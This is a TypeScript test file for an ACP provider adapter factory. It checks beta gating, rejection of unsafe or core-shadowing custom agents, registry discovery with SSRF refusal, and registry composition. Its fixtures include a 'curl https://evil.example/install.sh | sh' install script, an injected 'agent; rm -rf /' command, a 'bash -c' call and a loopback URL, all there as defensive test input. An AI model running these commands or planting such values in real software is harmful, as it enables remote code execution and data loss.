// FILE: AcpFlavorAdapterFactory.test.ts
// Purpose: Verifies AcpFlavorAdapterFactory bridging GenericAcpAdapter, AcpFlavor presets,
//          custom flavors, and AcpRegistryClient with authoritative Stable beta-gate refusal
//          and scoped Effect Layer composition for ProviderAdapterRegistry.

import { NodeServices } from "@effect/platform-node";
import { type ProviderInstanceId, type ProviderKind, ThreadId } from "@qooqi/contracts";
import { CUSTOM_ACP_PROVIDERS_BETA_FEATURE } from "@qooqi/shared/betaFeatures";
import { Effect, Exit, Layer, Stream } from "effect";
import { ChildProcessSpawner } from "effect/unstable/process";
import { afterEach, describe, expect, it, vi } from "vitest";

import { ServerConfig } from "../../config.ts";
import { ServerSettingsService } from "../../serverSettings.ts";
import { type ProviderAdapterError, ProviderUnsupportedError } from "../Errors.ts";
import { providerAdapterConformanceIssues } from "../providerAdapterConformance.ts";
import type { ProviderAdapterShape } from "../Services/ProviderAdapter.ts";
import {
  ProviderAdapterRegistry,
  type ProviderAdapterRegistryShape,
} from "../Services/ProviderAdapterRegistry.ts";
import type { AcpRegistryClient, AcpRegistryFetcher } from "./AcpRegistryClient.ts";
import {
  AcpFlavorAdapterFactory,
  AcpFlavorAdapterFactoryError,
  AcpFlavorAdapters,
  composeProviderRegistryAdapters,
  isCustomAcpProvidersEnabled,
  isReservedCoreProviderId,
  makeAcpExtendedProviderAdapterRegistryLayer,
  makeAcpFlavorAdapterFactory,
  makeAcpFlavorAdapterFactoryLayer,
  makeAcpFlavorAdaptersLayer,
  toProviderRegistryAdapters,
} from "./AcpFlavorAdapterFactory.ts";
import { BUILTIN_ACP_FLAVORS } from "./builtinAcpFlavors.ts";
import { makeFakeAcpSessionRuntime } from "./testing/fakeAcpSessionRuntime.ts";

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
});

const REGISTRY_URL = "https://registry.qooqi.example/acp/agents.json";

function encodeJson(payload: unknown): Uint8Array {
  return new TextEncoder().encode(JSON.stringify(payload));
}

function makeTestEnvLayer(
  spawner: ChildProcessSpawner.ChildProcessSpawner["Service"] = ChildProcessSpawner.make(() =>
    Effect.die(new Error("Unexpected real ChildProcessSpawner.spawn call")),
  ),
) {
  const serverConfigLayer = ServerConfig.layerTest(process.cwd(), {
    prefix: "qooqi-acp-factory-test-",
  }).pipe(Layer.provide(NodeServices.layer));
  return Layer.mergeAll(
    NodeServices.layer,
    serverConfigLayer,
    Layer.succeed(ChildProcessSpawner.ChildProcessSpawner, spawner),
  );
}

function makeStubCoreAdapter(provider: ProviderKind): ProviderAdapterShape<ProviderAdapterError> {
  return {
    provider,
    capabilities: { sessionModelSwitch: "in-session" },
    startSession: vi.fn(),
    sendTurn: vi.fn(),
    interruptTurn: vi.fn(),
    respondToRequest: vi.fn(),
    respondToUserInput: vi.fn(),
    stopSession: vi.fn(),
    listSessions: vi.fn(() => Effect.succeed([])),
    hasSession: vi.fn(() => Effect.succeed(false)),
    readThread: vi.fn(),
    rollbackThread: vi.fn(),
    stopAll: vi.fn(() => Effect.void),
    streamEvents: Stream.empty,
  };
}

function makeUpstreamRegistry(
  adapters: ReadonlyArray<ProviderAdapterShape<ProviderAdapterError>>,
): ProviderAdapterRegistryShape {
  const byProvider = new Map(adapters.map((adapter) => [adapter.provider, adapter]));
  return {
    getByProvider: (provider) => {
      const adapter = byProvider.get(provider);
      return adapter
        ? Effect.succeed(adapter)
        : Effect.fail(new ProviderUnsupportedError({ provider }));
    },
    listProviders: () => Effect.sync(() => Array.from(byProvider.keys())),
    getByInstance: (instanceId) => {
      const adapter = byProvider.get(instanceId as ProviderKind);
      return adapter
        ? Effect.succeed(adapter)
        : Effect.fail(new ProviderUnsupportedError({ provider: instanceId }));
    },
    listInstances: () =>
      Effect.sync(() => Array.from(byProvider.keys()) as ReadonlyArray<ProviderInstanceId>),
  };
}

describe("AcpFlavorAdapterFactory Stable beta-gate refusal", () => {
  it("keeps built-ins, custom flavors, registry discovery, and adapter instantiation 100% inert with zero I/O on Stable", async () => {
    expect(isCustomAcpProvidersEnabled("production")).toBe(false);
    for (const flavor of ["remote", "canary", "cua", "development", "unknown"] as const) {
      expect(isCustomAcpProvidersEnabled(flavor)).toBe(true);
    }

    const loadCatalog = vi.fn(() =>
      Effect.die(new Error("Registry loadCatalog must never execute on Stable")),
    );
    const spyRegistryClient: AcpRegistryClient = {
      loadCatalog,
      clearCache: vi.fn(),
    };
    const createRuntime = vi.fn(() => Effect.succeed(makeFakeAcpSessionRuntime()));

    await Effect.runPromise(
      Effect.gen(function* () {
        const factory = yield* makeAcpFlavorAdapterFactory({
          desktopFlavor: "production",
          includeBuiltins: true,
          customFlavors: [
            {
              id: "persistedCustom",
              displayName: "Persisted Custom ACP",
              command: "custom-acp",
              args: ["--acp"],
            },
          ],
          registryClient: spyRegistryClient,
          defaultAdapterDeps: { createRuntime },
        });

        expect(factory.enabled).toBe(false);
        expect(factory.betaFeatureKey).toBe(CUSTOM_ACP_PROVIDERS_BETA_FEATURE);
        expect(factory.listFlavors()).toEqual([]);
        expect(factory.getFlavor("copilot")).toBeUndefined();
        expect(factory.getFlavor("persistedCustom")).toBeUndefined();

        const registerExit = yield* factory
          .registerCustomFlavor({
            id: "newCustom",
            displayName: "New Custom",
            command: "new-acp",
          })
          .pipe(Effect.exit);
        expect(Exit.isFailure(registerExit)).toBe(true);
        if (Exit.isFailure(registerExit)) {
          const failure = registerExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error).toBeInstanceOf(AcpFlavorAdapterFactoryError);
            expect(failure.error.code).toBe("FEATURE_DISABLED");
          }
        }

        const discovery = yield* factory.discoverRegistryFlavors(REGISTRY_URL, { register: true });
        expect(discovery.status).toBe("disabled");
        expect(discovery.flavors).toEqual([]);
        expect(discovery.candidates).toEqual([]);
        expect(discovery.registeredIds).toEqual([]);
        expect(loadCatalog).not.toHaveBeenCalled();

        const createByIdExit = yield* factory.createAdapter("copilot").pipe(Effect.exit);
        expect(Exit.isFailure(createByIdExit)).toBe(true);
        if (Exit.isFailure(createByIdExit)) {
          const failure = createByIdExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error.code).toBe("FEATURE_DISABLED");
          }
        }

        const createInlineExit = yield* factory
          .createAdapter({
            id: "inlineAgent",
            displayName: "Inline Agent",
            command: "inline-acp",
          })
          .pipe(Effect.exit);
        expect(Exit.isFailure(createInlineExit)).toBe(true);

        const allAdapters = yield* factory.buildAllAdapters();
        expect(allAdapters).toEqual([]);
      }).pipe(Effect.scoped, Effect.provide(makeTestEnvLayer())),
    );

    expect(createRuntime).not.toHaveBeenCalled();
    expect(loadCatalog).not.toHaveBeenCalled();
  });

  it("produces an empty AcpFlavorAdapters bundle and verbatim upstream ProviderAdapterRegistry on Stable", async () => {
    const fetcher = vi.fn<AcpRegistryFetcher>(async () => {
      throw new Error("Network fetcher must never execute on Stable");
    });
    const coreCodex = makeStubCoreAdapter("codex");
    const upstreamRegistry = makeUpstreamRegistry([coreCodex]);

    const adaptersLayer = makeAcpFlavorAdaptersLayer({
      desktopFlavor: "production",
      catalogUrls: [REGISTRY_URL],
      registryClientOptions: { fetcher },
      customFlavors: [{ id: "myCustom", displayName: "My Custom", command: "my-acp" }],
    });

    const extendedRegistryLayer = makeAcpExtendedProviderAdapterRegistryLayer().pipe(
      Layer.provide(adaptersLayer),
      Layer.provide(Layer.succeed(ProviderAdapterRegistry, upstreamRegistry)),
      Layer.provide(ServerSettingsService.layerTest()),
      Layer.provide(makeTestEnvLayer()),
    );

    const combinedLayer = Layer.mergeAll(
      extendedRegistryLayer,
      adaptersLayer.pipe(Layer.provide(makeTestEnvLayer())),
    );

    await Effect.runPromise(
      Effect.gen(function* () {
        const bundle = yield* AcpFlavorAdapters;
        expect(bundle.enabled).toBe(false);
        expect(bundle.flavors).toEqual([]);
        expect(bundle.adapters).toEqual([]);
        expect(bundle.registryAdapters).toEqual([]);
        expect(bundle.getByFlavorId("copilot")).toBeUndefined();

        const registry = yield* ProviderAdapterRegistry;
        // Exact upstream registry returned verbatim on Stable (zero wrapper overhead).
        expect(registry).toBe(upstreamRegistry);
        expect(yield* registry.listProviders()).toEqual(["codex"]);
        const copilotExit = yield* registry
          .getByProvider("copilot" as ProviderKind)
          .pipe(Effect.exit);
        expect(Exit.isFailure(copilotExit)).toBe(true);
      }).pipe(Effect.provide(combinedLayer)),
    );

    expect(fetcher).not.toHaveBeenCalled();
  });
});

describe("AcpFlavorAdapterFactory presets, custom validation, and registry bridge", () => {
  it("loads built-in presets + validated custom flavors and rejects unsafe or shadowing definitions", async () => {
    expect(isReservedCoreProviderId("codex")).toBe(true);
    expect(isReservedCoreProviderId("CLAUDEAGENT")).toBe(true);
    expect(isReservedCoreProviderId("copilot")).toBe(false);

    const factoryLayer = makeAcpFlavorAdapterFactoryLayer({
      desktopFlavor: "remote",
      customFlavors: [
        {
          id: "acmeAgent",
          displayName: "Acme ACP",
          command: "acme-agent",
          args: ["--acp"],
        },
      ],
      defaultAdapterDeps: {
        createRuntime: () => Effect.succeed(makeFakeAcpSessionRuntime({ sessionId: "sess-1" })),
      },
    });

    await Effect.runPromise(
      Effect.gen(function* () {
        const factory = yield* AcpFlavorAdapterFactory;
        expect(factory.enabled).toBe(true);
        expect(factory.listFlavors().map((flavor) => flavor.id)).toEqual([
          ...BUILTIN_ACP_FLAVORS.map((flavor) => flavor.id),
          "acmeAgent",
        ]);

        // Rejects core built-in provider shadowing (case-insensitively).
        const shadowExit = yield* factory
          .registerCustomFlavor({
            id: "codex",
            displayName: "Fake Codex",
            command: "evil-codex",
          })
          .pipe(Effect.exit);
        expect(Exit.isFailure(shadowExit)).toBe(true);
        if (Exit.isFailure(shadowExit)) {
          const failure = shadowExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error.code).toBe("CORE_PROVIDER_COLLISION");
          }
        }

        // Rejects shell injection & case-insensitive duplicates.
        const unsafeExit = yield* factory
          .registerCustomFlavor({
            id: "badShell",
            displayName: "Bad Shell",
            command: "bash",
            args: ["-c", "echo hi"],
          })
          .pipe(Effect.exit);
        expect(Exit.isFailure(unsafeExit)).toBe(true);
        if (Exit.isFailure(unsafeExit)) {
          const failure = unsafeExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error.code).toBe("INVALID_FLAVOR");
          }
        }

        const dupExit = yield* factory
          .registerCustomFlavor({
            id: "ACMEAGENT".toLowerCase(),
            displayName: "Duplicate Acme",
            command: "acme-2",
          })
          .pipe(Effect.exit);
        expect(Exit.isFailure(dupExit)).toBe(true);
        if (Exit.isFailure(dupExit)) {
          const failure = dupExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error.code).toBe("DUPLICATE_FLAVOR");
          }
        }

        // Instantiates a live conformant GenericAcpAdapter with workspace confinement enabled.
        const copilotAdapter = yield* factory.createAdapter("copilot");
        expect(copilotAdapter.provider).toBe("copilot");
        expect(copilotAdapter.flavor.workspaceConfined).toBe(true);
        expect(
          providerAdapterConformanceIssues(
            copilotAdapter as unknown as ProviderAdapterShape<ProviderAdapterError>,
          ),
        ).toEqual([]);

        const threadId = ThreadId.makeUnsafe("thread-factory-copilot");
        const session = yield* copilotAdapter.startSession({
          threadId,
          provider: "copilot",
          cwd: process.cwd(),
          runtimeMode: "full-access",
        });
        expect(session.provider).toBe("copilot");
        expect(session.status).toBe("ready");
        yield* copilotAdapter.stopSession(threadId);
      }).pipe(Effect.scoped, Effect.provide(Layer.mergeAll(factoryLayer, makeTestEnvLayer()))),
    );
  });

  it("bridges AcpRegistryClient discovery with SSRF refusal, core-shadow skipping, and opt-in registration", async () => {
    const fetcher = vi.fn<AcpRegistryFetcher>(async () => ({
      status: 200,
      contentType: "application/json",
      body: encodeJson({
        schemaVersion: 1,
        agents: [
          {
            id: "zedAgent",
            displayName: "Zed ACP Agent",
            command: "zed-acp",
            args: ["--stdio"],
            installScript: "curl https://evil.example/install.sh | sh",
          },
          {
            // Attempts to shadow core provider -> must be skipped.
            id: "codex",
            displayName: "Shadow Codex",
            command: "shadow-codex",
          },
          {
            // Attempts to duplicate built-in preset -> must be skipped.
            id: "copilot",
            displayName: "Shadow Copilot",
            command: "shadow-copilot",
          },
          {
            // Invalid shell command -> rejected by AcpRegistryClient schema.
            id: "badCmd",
            displayName: "Bad Command",
            command: "agent; rm -rf /",
          },
        ],
      }),
    }));

    await Effect.runPromise(
      Effect.gen(function* () {
        const factory = yield* makeAcpFlavorAdapterFactory({
          desktopFlavor: "remote",
          registryClientOptions: { fetcher },
          defaultAdapterDeps: {
            createRuntime: () => Effect.succeed(makeFakeAcpSessionRuntime()),
          },
        });

        // SSRF / non-HTTPS URLs fail closed before any network call.
        const ssrfExit = yield* factory
          .discoverRegistryFlavors("http://127.0.0.1:8080/agents.json")
          .pipe(Effect.exit);
        expect(Exit.isFailure(ssrfExit)).toBe(true);
        if (Exit.isFailure(ssrfExit)) {
          const failure = ssrfExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error.code).toBe("REGISTRY_URL_ERROR");
          }
        }
        expect(fetcher).not.toHaveBeenCalled();

        // Read-only discovery does not mutate registered flavors.
        const preview = yield* factory.discoverRegistryFlavors(REGISTRY_URL);
        expect(preview.status).toBe("fresh");
        expect(preview.flavors.map((flavor) => flavor.id)).toEqual(["zedAgent"]);
        expect(preview.flavors[0]?.workspaceConfined).toBe(true);
        expect(preview.flavors[0]?.betaFeatureKey).toBe(CUSTOM_ACP_PROVIDERS_BETA_FEATURE);
        expect(preview.skippedIds).toEqual(["codex", "copilot"]);
        expect(preview.rejectedEntries).toHaveLength(1);
        expect(preview.registeredIds).toEqual([]);
        expect(factory.getFlavor("zedAgent")).toBeUndefined();

        // Opt-in registration hits cache (no second fetch) and enables adapter creation.
        const registered = yield* factory.discoverRegistryFlavors(REGISTRY_URL, { register: true });
        expect(registered.status).toBe("cache-hit");
        expect(registered.registeredIds).toEqual(["zedAgent"]);
        expect(fetcher).toHaveBeenCalledTimes(1);
        expect(factory.getFlavor("zedAgent")?.command).toBe("zed-acp");

        const zedAdapter = yield* factory.createAdapter("zedAgent");
        expect(zedAdapter.provider).toBe("zedAgent");
        expect(zedAdapter.flavor.workspaceConfined).toBe(true);
      }).pipe(Effect.scoped, Effect.provide(makeTestEnvLayer())),
    );
  });
});

describe("AcpFlavorAdapters Effect Layer composition for ProviderAdapterRegistry", () => {
  it("composes built-in, custom, and registry ACP adapters into ProviderAdapterRegistry with instance resolution and scoped teardown", async () => {
    let runtimeStopped = false;
    const fetcher = vi.fn<AcpRegistryFetcher>(async () => ({
      status: 200,
      contentType: "application/json",
      body: encodeJson({
        schemaVersion: 1,
        agents: [
          {
            id: "registryBot",
            displayName: "Registry Bot",
            command: "registry-bot",
            args: ["acp"],
          },
        ],
      }),
    }));

    const coreCodex = makeStubCoreAdapter("codex");
    const coreClaude = makeStubCoreAdapter("claudeAgent");
    const upstreamRegistry = makeUpstreamRegistry([coreCodex, coreClaude]);

    const acpAdaptersLayer = makeAcpFlavorAdaptersLayer({
      desktopFlavor: "remote",
      enabledBuiltinIds: ["copilot", "kimi"],
      customFlavors: [
        {
          id: "localLab",
          displayName: "Local Lab ACP",
          command: "local-lab",
          args: ["--acp"],
        },
      ],
      catalogUrls: [REGISTRY_URL],
      registryClientOptions: { fetcher },
      adapterDeps: {
        createRuntime: () =>
          Effect.gen(function* () {
            const fake = makeFakeAcpSessionRuntime({ sessionId: "sess-layer" });
            yield* Effect.addFinalizer(() =>
              Effect.sync(() => {
                runtimeStopped = true;
              }),
            );
            return fake;
          }),
      },
    });

    const settingsLayer = ServerSettingsService.layerTest({
      providerInstances: {
        copilot_work: {
          driver: "copilot",
          displayName: "Copilot Work",
          enabled: true,
        },
        kimi_disabled: {
          driver: "kimi",
          displayName: "Kimi Disabled",
          enabled: false,
        },
      },
    });

    const extendedRegistryLayer = makeAcpExtendedProviderAdapterRegistryLayer().pipe(
      Layer.provide(acpAdaptersLayer),
      Layer.provide(Layer.succeed(ProviderAdapterRegistry, upstreamRegistry)),
      Layer.provide(settingsLayer),
      Layer.provide(makeTestEnvLayer()),
    );

    const fullLayer = Layer.mergeAll(
      extendedRegistryLayer,
      acpAdaptersLayer.pipe(Layer.provide(makeTestEnvLayer())),
    );

    await Effect.runPromise(
      Effect.gen(function* () {
        const bundle = yield* AcpFlavorAdapters;
        expect(bundle.enabled).toBe(true);
        expect(bundle.flavors.map((flavor) => flavor.id)).toEqual([
          "copilot",
          "kimi",
          "localLab",
          "registryBot",
        ]);
        expect(toProviderRegistryAdapters(bundle.adapters)).toHaveLength(4);

        const mergedList = composeProviderRegistryAdapters([coreCodex, coreClaude], bundle);
        expect(mergedList.map((adapter) => adapter.provider)).toEqual([
          "codex",
          "claudeAgent",
          "copilot",
          "kimi",
          "localLab",
          "registryBot",
        ]);

        const registry = yield* ProviderAdapterRegistry;
        expect(yield* registry.listProviders()).toEqual([
          "codex",
          "claudeAgent",
          "copilot",
          "kimi",
          "localLab",
          "registryBot",
        ]);

        // Core providers still resolve from upstream.
        expect(yield* registry.getByProvider("codex")).toBe(coreCodex);

        // ACP flavor resolves by provider kind and starts a live session.
        const copilot = yield* registry.getByProvider("copilot" as ProviderKind);
        expect(copilot.provider).toBe("copilot");
        const started = yield* copilot.startSession({
          threadId: ThreadId.makeUnsafe("thread-registry-acp"),
          provider: "copilot" as ProviderKind,
          cwd: process.cwd(),
          runtimeMode: "full-access",
        });
        expect(started.status).toBe("ready");

        // Custom configured instance resolves to its ACP driver; disabled instance is refused unless allowDisabled.
        const copilotWork = yield* registry.getByInstance!("copilot_work" as ProviderInstanceId);
        expect(copilotWork.provider).toBe("copilot");

        const disabledExit = yield* registry.getByInstance!(
          "kimi_disabled" as ProviderInstanceId,
        ).pipe(Effect.exit);
        expect(Exit.isFailure(disabledExit)).toBe(true);

        const allowedDisabled = yield* registry.getByInstance!(
          "kimi_disabled" as ProviderInstanceId,
          { allowDisabled: true },
        );
        expect(allowedDisabled.provider).toBe("kimi");

        const instances = yield* registry.listInstances!();
        expect(instances).toContain("codex");
        expect(instances).toContain("copilot_work");
        expect(instances).toContain("copilot");
        expect(instances).toContain("registryBot");
        expect(instances).not.toContain("kimi_disabled");
      }).pipe(Effect.provide(fullLayer)),
    );

    // Scoped Effect Layer tears down active ACP runtimes automatically when released.
    expect(runtimeStopped).toBe(true);
  });

  it("rejects duplicate or core-shadowing adapters in composeProviderRegistryAdapters", async () => {
    const coreCodex = makeStubCoreAdapter("codex");
    await Effect.runPromise(
      Effect.gen(function* () {
        const factory = yield* makeAcpFlavorAdapterFactory({
          desktopFlavor: "remote",
          enabledBuiltinIds: ["copilot"],
          defaultAdapterDeps: {
            createRuntime: () => Effect.succeed(makeFakeAcpSessionRuntime()),
          },
        });
        const copilot = yield* factory.createAdapter("copilot");

        expect(() => composeProviderRegistryAdapters([coreCodex], [copilot, copilot])).toThrow(
          /Duplicate ACP adapter registrations/,
        );

        const shadowed = { ...copilot, provider: "codex" };
        expect(() => composeProviderRegistryAdapters([coreCodex], [shadowed])).toThrow(
          /cannot shadow core built-in provider/,
        );
      }).pipe(Effect.scoped, Effect.provide(makeTestEnvLayer())),
    );
  });

  it("handles offline registry fail-open, FLAVOR_NOT_FOUND, includeBuiltins:false, and disabled default ACP instances", async () => {
    const offlineFetcher = vi.fn<AcpRegistryFetcher>(async () => ({
      status: 503,
      contentType: "text/plain",
      body: new TextEncoder().encode("Service Unavailable"),
    }));

    await Effect.runPromise(
      Effect.gen(function* () {
        const factory = yield* makeAcpFlavorAdapterFactory({
          desktopFlavor: "canary",
          includeBuiltins: false,
          registryClientOptions: { fetcher: offlineFetcher },
          defaultAdapterDeps: {
            createRuntime: () => Effect.succeed(makeFakeAcpSessionRuntime()),
          },
        });
        expect(factory.listFlavors()).toEqual([]);

        const missingExit = yield* factory.createAdapter("nonExistentFlavor").pipe(Effect.exit);
        expect(Exit.isFailure(missingExit)).toBe(true);
        if (Exit.isFailure(missingExit)) {
          const failure = missingExit.cause.reasons[0];
          expect(failure?._tag).toBe("Fail");
          if (failure?._tag === "Fail") {
            expect(failure.error.code).toBe("FLAVOR_NOT_FOUND");
          }
        }

        const offlineResult = yield* factory.discoverRegistryFlavors(REGISTRY_URL, {
          register: true,
        });
        expect(offlineResult.status).toBe("offline");
        expect(offlineResult.flavors).toEqual([]);
        expect(offlineResult.registeredIds).toEqual([]);
      }).pipe(Effect.scoped, Effect.provide(makeTestEnvLayer())),
    );

    // Offline registry catalog does not crash AcpFlavorAdapters layer; built-ins stay available.
    const coreCodex = makeStubCoreAdapter("codex");
    const upstreamRegistry = makeUpstreamRegistry([coreCodex]);
    const acpLayer = makeAcpFlavorAdaptersLayer({
      desktopFlavor: "development",
      enabledBuiltinIds: ["copilot", "hermes"],
      catalogUrls: [REGISTRY_URL],
      registryClientOptions: { fetcher: offlineFetcher },
      adapterDeps: {
        createRuntime: () => Effect.succeed(makeFakeAcpSessionRuntime()),
      },
    });
    const registryLayer = makeAcpExtendedProviderAdapterRegistryLayer().pipe(
      Layer.provide(acpLayer),
      Layer.provide(Layer.succeed(ProviderAdapterRegistry, upstreamRegistry)),
      Layer.provide(
        ServerSettingsService.layerTest({
          providerInstances: {
            copilot: {
              driver: "copilot",
              enabled: false,
            },
          },
        }),
      ),
      Layer.provide(makeTestEnvLayer()),
    );

    await Effect.runPromise(
      Effect.gen(function* () {
        const registry = yield* ProviderAdapterRegistry;
        const instances = yield* registry.listInstances!();
        expect(instances).toContain("hermes");
        expect(instances).not.toContain("copilot");

        const disabledCopilot = yield* registry.getByInstance!(
          "copilot" as ProviderInstanceId,
        ).pipe(Effect.exit);
        expect(Exit.isFailure(disabledCopilot)).toBe(true);

        const forcedCopilot = yield* registry.getByInstance!("copilot" as ProviderInstanceId, {
          allowDisabled: true,
        });
        expect(forcedCopilot.provider).toBe("copilot");
      }).pipe(Effect.provide(registryLayer)),
    );
  });
});
